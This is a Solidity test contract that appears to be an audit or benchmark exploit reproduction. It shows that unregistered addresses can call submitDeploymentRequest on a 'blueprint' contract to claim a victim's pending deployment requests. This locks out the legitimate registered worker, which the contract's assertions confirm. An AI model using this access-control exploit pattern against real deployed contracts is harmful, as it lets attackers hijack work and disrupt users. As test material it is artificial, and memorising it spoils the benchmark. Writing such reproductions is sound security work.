// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L07_r1 is ExhibitHarness {
    address private constant VICTIM = address(0xBEEF);
    address private constant WORKER = address(0xCAFE);
    address private constant ATTACKER1 = address(0xB0B1);
    address private constant ATTACKER2 = address(0xB0B2);

    function _createRequest(address user, bytes32 pid, string memory proposal, string memory url)
        private
        returns (bytes32)
    {
        vm.prank(user);
        return blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);
    }

    function _submitData(bytes32 pid, bytes32 req) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        // Legitimate worker registers a public key.
        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 pid1 = keccak256("project-1");
        bytes32 pid2 = keccak256("project-2");
        bytes32 pid3 = keccak256("project-3");

        bytes32 req1 = _createRequest(VICTIM, pid1, "proposal-1", "server-1");
        bytes32 req2 = _createRequest(VICTIM, pid2, "proposal-2", "server-2");
        bytes32 req3 = _createRequest(VICTIM, pid3, "proposal-3", "server-3");

        // Legitimate worker successfully claims the first request before the attack.
        vm.prank(WORKER);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), _submitData(pid1, req1));
        assertTrue(okBefore, "legitimate worker could not claim before attack");

        // Unregistered attackers claim the remaining pending requests.
        vm.prank(ATTACKER1);
        blueprint.submitDeploymentRequest(pid2, req2);
        vm.prank(ATTACKER2);
        blueprint.submitDeploymentRequest(pid3, req3);

        // Legitimate worker can no longer claim the attacked request.
        vm.prank(WORKER);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), _submitData(pid2, req2));
        assertFalse(okAfter, "legitimate worker still able to claim attacked request");
    }
}
